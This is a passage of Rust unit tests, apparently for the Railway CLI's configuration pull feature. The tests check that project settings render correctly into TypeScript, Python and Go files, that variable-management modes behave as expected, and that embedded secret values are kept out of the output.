        assert!(rendered_github.contains("branch: \"feature\""));
        let rendered_main = render_source(
            &json!({ "repo": "railwayapp/nixpacks", "branch": "main" }),
            AuthoringLang::TypeScript,
        );
        assert!(rendered_main.contains("branch: \"main\""));
        assert!(!rendered_github.contains("autoUpdates"));
        assert!(
            !render_source(&unsupported_source, AuthoringLang::TypeScript).contains("autoUpdates")
        );
    }

    #[test]
    fn pull_renderer_omits_branch_only_for_the_pr_repo() {
        let pr = service_resource(
            json!({ "repo": "Acme/API", "branch": "feat/login" }),
            json!({}),
        );
        let mut other =
            service_resource(json!({ "repo": "other/lib", "branch": "main" }), json!({}));
        other.address = Some("service.lib".into());
        other.name = "lib".into();
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject { name: "app".into() }),
            resources: vec![pr, other],
        };
        let rendered = render_graph_as_railway_following(
            &graph,
            true,
            AuthoringLang::TypeScript,
            true,
            Some("acme/api"),
            None,
        );
        assert!(rendered.contains("github(\"Acme/API\")"));
        assert!(!rendered.contains("feat/login"));
        assert!(rendered.contains("branch: \"main\""));
    }

    #[test]
    fn pull_renderer_preserves_database_deploy_overrides() {
        let mut rendered = String::new();
        render_database_deploy_overrides(
            Some(&json!({
                "startCommand": "redis-server --save 60 1",
                "limitOverride": { "containers": { "cpu": 4 } },
                "requiredMountPath": "/data"
            })),
            "cache",
            AuthoringLang::TypeScript,
            &mut rendered,
        );

        assert!(rendered.contains("startCommand"));
        assert!(rendered.contains("limitOverride"));
        assert!(!rendered.contains("requiredMountPath"));

        let mut python = String::new();
        render_database_deploy_overrides(
            Some(&json!({
                "limitOverride": { "containers": { "memoryBytes": 2147483648_i64 } }
            })),
            "db",
            AuthoringLang::Python,
            &mut python,
        );
        assert!(python.contains("with_fields(deploy="));
        assert!(python.contains("memoryBytes"));
    }

    #[test]
    fn pull_renderer_keeps_pre_deploy_timeout_in_the_deploy_block() {
        let resource = service_resource(
            json!({ "image": "ghcr.io/acme/web:1" }),
            json!({ "preDeployCommand": ["npm run migrate"], "preDeployTimeoutSeconds": 600 }),
        );

        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );

        assert!(rendered.contains("preDeploy: \"npm run migrate\""));
        assert!(rendered.contains("preDeployTimeoutSeconds: 600"));
    }

    #[test]
    fn pull_renderer_preserves_registry_credentials_for_image_sources() {
        let resource = service_resource(
            json!({ "image": "ghcr.io/acme/private:latest" }),
            json!({ "registryCredentials": { "username": "*****", "password": "*****" } }),
        );

        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );

        assert!(rendered.contains("source: image"));
        assert!(rendered.contains("registryCredentials"));
    }

    #[test]
    fn authoring_file_for_write_keeps_an_existing_python_file() {
        let root = tempfile::tempdir().unwrap();
        let railway_dir = root.path().join(".railway");
        fs::create_dir_all(&railway_dir).unwrap();
        let py = railway_dir.join("railway.py");
        fs::write(&py, "from railway_sdk import project\n").unwrap();

        assert_eq!(authoring_file_for_write(root.path()).unwrap(), py);
    }

    #[test]
    fn authoring_file_for_write_errors_when_two_languages_exist() {
        let root = tempfile::tempdir().unwrap();
        let railway_dir = root.path().join(".railway");
        fs::create_dir_all(&railway_dir).unwrap();
        fs::write(railway_dir.join("railway.ts"), "").unwrap();
        fs::write(railway_dir.join("railway.py"), "").unwrap();

        let error = authoring_file_for_write(root.path())
            .unwrap_err()
            .to_string();
        assert!(error.contains("Multiple Railway configuration files"));
    }

    #[test]
    fn pull_renderer_emits_python_when_asked() {
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject {
                name: "demo".to_string(),
            }),
            resources: vec![service_resource(
                json!({ "repo": "org/app" }),
                json!({ "startCommand": "./app" }),
            )],
        };
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::Python, true);
        assert!(rendered.contains("from railway_sdk import"));
        assert!(rendered.contains("def main(ctx=None):"));
        assert!(rendered.contains("source=github(\"org/app\")"));
        assert!(rendered.contains("start=\"./app\""));
        assert!(!rendered.contains("railway.ts"));
        assert!(!rendered.contains("defineRailway"));
    }

    #[test]
    fn pull_renderer_emits_go_when_asked() {
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject {
                name: "demo".to_string(),
            }),
            resources: vec![service_resource(
                json!({ "repo": "org/app" }),
                json!({ "startCommand": "./app" }),
            )],
        };
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::Go, true);
        assert!(rendered.contains("github.com/railwayapp/railway-go-sdk"));
        assert!(rendered.contains("func Railway(ctx railway.Context)"));
        assert!(rendered.contains("railway.Github(\"org/app\")"));
        assert!(rendered.contains("\"start\": \"./app\""));
        assert!(rendered.contains("railway.ServiceNamed"));
    }

    #[test]
    fn variables_mode_requires_a_flag_when_not_interactive() {
        let error = resolve_variables_mode(None, false).unwrap_err().to_string();
        assert_eq!(error, "Pass --variables=managed or --variables=unmanaged.");
        assert_eq!(
            resolve_variables_mode(Some(VariablesMode::Unmanaged), false).unwrap(),
            VariablesMode::Unmanaged
        );
    }

    #[test]
    fn include_variables_conflicts_with_unmanaged() {
        let error = reject_unmanaged_include(VariablesMode::Unmanaged, PulledValues::All)
            .unwrap_err()
            .to_string();
        assert_eq!(
            error,
            "--include-variables cannot be used with --variables=unmanaged."
        );
        let error = reject_unmanaged_include(VariablesMode::Unmanaged, PulledValues::References)
            .unwrap_err()
            .to_string();
        assert_eq!(
            error,
            "--include-references cannot be used with --variables=unmanaged."
        );
        assert!(reject_unmanaged_include(VariablesMode::Managed, PulledValues::All).is_ok());
        assert!(reject_unmanaged_include(VariablesMode::Managed, PulledValues::References).is_ok());
        assert!(reject_unmanaged_include(VariablesMode::Unmanaged, PulledValues::Masked).is_ok());
    }

    #[test]
    fn include_references_conflicts_with_include_variables() {
        use clap::Parser;
        #[derive(Parser)]
        struct Cli {
            #[clap(flatten)]
            pull: PullArgs,
        }
        assert!(Cli::try_parse_from(["pull", "--include-references"]).is_ok());
        assert!(
            Cli::try_parse_from(["pull", "--include-references", "--include-variables"]).is_err()
        );
    }

    #[test]
    fn reference_only_values_are_recognised() {
        for text in [
            "${{Postgres.DATABASE_URL}}",
            "${{shared.API_URL}}",
            "${{\"api.v2\".PORT}}",
            " ${{RAILWAY_PRIVATE_DOMAIN}} ",
            "${{RAILWAY_PRIVATE_DOMAIN}}:${{PORT}}",
            "postgresql://${{PGUSER}}:${{POSTGRES_PASSWORD}}@${{RAILWAY_PRIVATE_DOMAIN}}:${{PGPORT}}/${{PGDATABASE}}",
            "redis://${{Redis.REDISHOST}}",
        ] {
            assert!(crate::iac::is_reference_only(text), "{text}");
        }
        for text in [
            "",
            "production",
            "postgres://${{X}}:secret@${{Y}}",
            "${{Postgres.PGHOST}}:5432",
            "https://${{web.RAILWAY_PUBLIC_DOMAIN}}/v1",
            "Bearer ${{shared.TOKEN}}",
            "${{}}",
            "${{unterminated",
            "${{X}}$",
            "secret ://${{X}}",
        ] {
            assert!(!crate::iac::is_reference_only(text), "{text}");
        }
    }

    #[test]
    fn include_references_keeps_references_and_preserves_everything_else() {
        let mut resource = service_resource(json!({ "image": "nginx" }), json!({}));
        resource.variables = Some(
            json!({
                "DATABASE_URL": { "type": "literal", "value": "${{Postgres.DATABASE_URL}}" },
                "MIXED": { "type": "literal", "value": "postgres://${{Postgres.PGUSER}}:hunter2@${{Postgres.PGHOST}}" },
                "NODE_ENV": { "type": "literal", "value": "production" },
                "SESSION_KEY": { "type": "literal", "value": "abc", "generator": "${{secret(32)}}" },
                "GENERATED_REF": { "type": "literal", "value": "${{X.Y}}", "generator": "${{secret(32)}}" },
                "SEALED": { "type": "preserve" }
            })
            .as_object()
            .unwrap()
            .clone(),
        );
        let mut graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject {
                name: "demo".into(),
            }),
            resources: vec![resource],
        };
        keep_only_reference_variables(&mut graph);
        let variables = graph.resources[0].variables.as_ref().unwrap();
        assert_eq!(
            variables["DATABASE_URL"],
            json!({ "type": "literal", "value": "${{Postgres.DATABASE_URL}}" })
        );
        for key in ["MIXED", "NODE_ENV", "SEALED"] {
            assert_eq!(variables[key], json!({ "type": "preserve" }), "{key}");
        }
        for key in ["SESSION_KEY", "GENERATED_REF"] {
            assert_eq!(
                variables[key],
                json!({ "type": "preserve", "generator": "${{secret(32)}}" }),
                "{key}"
            );
        }

        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        assert!(
            rendered.contains("DATABASE_URL: \"${{Postgres.DATABASE_URL}}\""),
            "{rendered}"
        );
        assert!(rendered.contains("MIXED: preserve()"), "{rendered}");
        assert!(!rendered.contains("hunter2"), "{rendered}");
        assert!(!rendered.contains("production"), "{rendered}");

        let mut again = graph.clone();
        keep_only_reference_variables(&mut again);
        assert_eq!(
            serde_json::to_value(&again).unwrap(),
            serde_json::to_value(&graph).unwrap()
        );
    }

    #[test]
    fn variables_prompt_options_are_the_two_policy_lines() {
        assert_eq!(
            VariablesMode::Managed.to_string(),
            "managed — this file owns every variable on these services"
        );
        assert_eq!(
            VariablesMode::Unmanaged.to_string(),
            "unmanaged — IaC never reads or writes variables (use with secret managers like Doppler)"
        );
    }

    #[test]
    fn pull_renderer_assigns_database_pitr_variables_to_variables() {
        let mut resource = database_resource("MySQL", "mysql", None);
        resource.variables = Some(
            json!({
                "BINLOG_ARCHIVE_SECRET": { "type": "preserve" },
                "BINLOG_ARCHIVE_PATH": { "type": "literal", "value": "binlogs/main" }
            })
            .as_object()
            .unwrap()
            .clone(),
        );
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject {
                name: "demo".into(),
            }),
            resources: vec![resource],
        };

        let ts = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        // `env` on a database node is the read-only reference accessor:
        // assigning to it throws when the file is evaluated.
        assert!(!ts.contains(".env = "), "{ts}");
        assert!(ts.contains(".variables = {"), "{ts}");
        assert!(ts.contains("BINLOG_ARCHIVE_SECRET: preserve(),"), "{ts}");
        assert!(
            ts.contains("BINLOG_ARCHIVE_PATH: { type: \"literal\", value: \"binlogs/main\" },"),
            "{ts}"
        );
    }

    #[test]
    fn pull_renderer_writes_variables_policy_for_both_modes() {
        let mut resource = service_resource(json!({ "image": "nginx" }), json!({}));
        resource.variables = Some(
            json!({
                "SECRET": { "type": "preserve" },
                "NODE_ENV": { "type": "literal", "value": "production" }
            })
            .as_object()
            .unwrap()
            .clone(),
        );
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject {
                name: "demo".into(),
            }),
            resources: vec![resource],
        };

        let ts_managed = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        let ts_unmanaged = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, false);
        assert!(ts_managed.contains("variables: { managed: true }"));
        assert!(ts_managed.find("variables:").unwrap() < ts_managed.find("resources:").unwrap());
        assert!(ts_managed.contains("SECRET: preserve()"));
        assert!(ts_managed.contains("NODE_ENV: \"production\""));
        assert!(ts_unmanaged.contains("variables: { managed: false }"));
        assert!(!ts_unmanaged.contains("env:"));
        assert!(!ts_unmanaged.contains("preserve()"));
        assert!(!ts_unmanaged.contains("NODE_ENV"));

        let py_managed = render_graph_as_railway(&graph, true, AuthoringLang::Python, true);
        let py_unmanaged = render_graph_as_railway(&graph, true, AuthoringLang::Python, false);
        assert!(py_managed.contains("variables={\"managed\": True}"));
        assert!(py_managed.find("variables=").unwrap() < py_managed.find("resources=").unwrap());
        assert!(py_managed.contains("preserve()"));
        assert!(py_unmanaged.contains("variables={\"managed\": False}"));
        assert!(!py_unmanaged.contains("env="));
        assert!(!py_unmanaged.contains("preserve()"));

        let go_managed = render_graph_as_railway(&graph, true, AuthoringLang::Go, true);
        let go_unmanaged = render_graph_as_railway(&graph, true, AuthoringLang::Go, false);
        assert!(go_managed.contains("railway.ProjectConfig{"));
        assert!(go_managed.contains("Variables: &railway.VariablesPolicy{Managed: true}"));
        assert!(go_managed.contains("railway.Preserve()"));
        assert!(go_unmanaged.contains("Variables: &railway.VariablesPolicy{Managed: false}"));
        assert!(!go_unmanaged.contains("\"env\""));
        assert!(!go_unmanaged.contains("Preserve"));
    }
}
